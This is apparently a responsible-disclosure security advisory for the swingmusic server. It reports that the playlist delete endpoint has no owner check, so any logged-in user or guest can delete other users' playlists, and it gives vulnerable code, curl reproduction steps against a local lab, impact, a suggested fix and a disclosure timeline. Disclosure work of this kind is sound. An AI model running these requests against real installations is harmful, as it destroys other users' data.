https://github.com/swingmx/swingmusic

# DELETE /playlists/<id>/delete removes any user's playlist (CWE-862 / CWE-639)

**Affected versions <= 2.1.14**

## Summary

Every other playlist operation filters on the caller's `userid`. The delete route calls the generic `Base.remove_one(id)`, which issues `DELETE FROM playlist WHERE id = :id` with no owner condition. Any authenticated account, including the read-limited `guest` role, can delete any other user's playlist by integer id.

## Details

`src/swingmusic/api/playlist.py`:

```python
@api.delete("/<playlistid>/delete")
def remove_playlist(path: PlaylistIDPath):
    """
    Delete playlist
    """
    PlaylistTable.remove_one(path.playlistid)
    playlistlib.cleanup_playlist_images()
    return {"msg": "Done"}, 200
```

`src/swingmusic/db/__init__.py` (base class, not overridden by `PlaylistTable`):

```python
@classmethod
def remove_one(cls, id: int):
    return next(cls.execute(delete(cls).where(cls.id == id), commit=True))
```

Compare the owner-scoped siblings in `src/swingmusic/db/userdata.py`, for example:

```python
def get_by_id(cls, id: int):
    ... select(cls).where((cls.id == id) & (cls.userid == get_current_userid()))
def update_one(cls, id: int, playlist: dict[str, Any]):
    ... .where((cls.id == id) & (cls.userid == get_current_userid()))
```

`get_by_id`, `update_one`, `update_settings`, `append_to_playlist`, `remove_from_playlist`, `remove_image` and `get_trackhashes` all carry `cls.userid == get_current_userid()`. The delete route is the only playlist write that does not. Neither `admin_required` nor any ownership check is applied in the view (the auth layer only verifies a valid JWT).

## Steps To Reproduce

Environment: Docker, python 3.11-slim, `python -m swingmusic --config /config`, listening on 127.0.0.1:17101. Cookie jars `cj_<user>` hold the access cookie from `/auth/login`.

```
B=http://127.0.0.1:17101
# first user becomes admin
curl -s -X POST $B/auth/profile/create -H 'Content-Type: application/json' -d '{"username":"admin1","password":"adminpw1","roles":[]}'
curl -s -c cj_admin1 -X POST $B/auth/login -H 'Content-Type: application/json' -d '{"username":"admin1","password":"adminpw1"}'
curl -s -b cj_admin1 -X POST $B/auth/profile/create -H 'Content-Type: application/json' -d '{"username":"alice","password":"alicepw1"}'
curl -s -b cj_admin1 -X POST $B/auth/profile/create -H 'Content-Type: application/json' -d '{"username":"mallory","password":"mallorypw"}'
curl -s -b cj_admin1 -X POST $B/auth/profile/guest/create
curl -s -c cj_alice   -X POST $B/auth/login -H 'Content-Type: application/json' -d '{"username":"alice","password":"alicepw1"}'
curl -s -c cj_mallory -X POST $B/auth/login -H 'Content-Type: application/json' -d '{"username":"mallory","password":"mallorypw"}'
curl -s -c cj_guest   -X POST $B/auth/login -H 'Content-Type: application/json' -d '{"username":"guest","password":"guest"}'
```

1. Alice creates a playlist: `curl -s -b cj_alice -X POST $B/playlists/new -H 'Content-Type: application/json' -d '{"name":"alice private mix"}'` returns the playlist with `"id":1`. Mallory creates her own (`"id":2`).

2. Controls, mallory against alice's playlist 1: `GET $B/playlists/1` returns 404; `POST $B/playlists/1/pin_unpin` returns `{"error":"Playlist not found"}` 404. Against a second playlist of alice (id 3), a valid multipart update `PUT $B/playlists/3/update -F name=hijack -F settings={} -F image=@p.png;type=image/png` returns `{"error":"Playlist not found"}` 404 and alice's playlist keeps its name `alice mix 2`. Anonymous `DELETE $B/playlists/3/delete` returns 401.

3. Alice's list before: `curl -s -b cj_alice $B/playlists | jq -c '[.data[]|{id,name}]'` prints `[{"id":1,"name":"alice private mix"}]`.

4. Exploit, mallory deletes alice's playlist:

```
curl -s -b cj_mallory -w " %{http_code}\n" -X DELETE $B/playlists/1/delete
```
Result: `{"msg":"Done"} 200`.

5. Alice's list after: `{"data":[],"saved_mixes":0}`; `GET $B/playlists/1` as alice returns 404. Mallory's own playlist (id 2) is untouched, so the effect is cross-user.

6. Guest role: the guest session (`cj_guest`) creates a playlist (200) and is refused `PUT /auth/profile/update` ("Cannot update guest user" 400) and admin settings (`PUT /notsettings/update` returns "Only admins can do that!" 403). The same guest session then `DELETE $B/playlists/3/delete` (alice's second playlist) returns `{"msg":"Done"} 200`, and alice's list becomes `[]`.

Not executed: tracks inside the deleted playlists (no music library mounted), and the effect on playlist image files.

## Impact

Any logged-in user, and the guest role that the app offers as a restricted account, can permanently delete any other user's playlists, one request per playlist id, with sequential integer ids. Playlists are per-user data in a multi-user installation, so this is cross-user data destruction. Scope is limited to playlist deletion: reading, renaming, pinning and editing other users' playlists are correctly refused (404), and no admin-only action was reachable. The deleted playlist is not recoverable through the API.

## Suggested fix

Add a `PlaylistTable.remove_one` override (or a new `delete_by_id`) with `.where((cls.id == id) & (cls.userid == get_current_userid()))`, matching the other playlist methods, and call it from `remove_playlist`.

Additional observations from a second independent run: deleting a playlist that has an image also removes that playlist's image and thumbnail files. Playlists containing tracks were not tested because no music library was mounted. The guest account in the lab was created by an administrator through the profile endpoint, and whether a guest exists by default was not verified. Related public issue [#508](https://github.com/swingmx/swingmusic/issues/508) (every playlist's custom image deleted after an update or delete) has a different root cause in `cleanup_playlist_images()`, and does not mention the missing owner filter.

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N (5.4, Medium)
CWE-862: Missing Authorization
CWE-639: Authorization Bypass Through User-Controlled Key

## Disclosure
 - 15 Nov 2026 - opened https://github.com/swingmx/swingmusic/security/advisories/GHSA-832m-4h5v-cc5f
 - fixed in [48824af](https://github.com/swingmx/swingmusic/commit/48824afbd08a964c9ceeb50a044e31c0185eee28), patch rolled out with the next release

<img width="1061" height="1141" alt="image" src="images/swingmusic-fix-confirmation.png" />
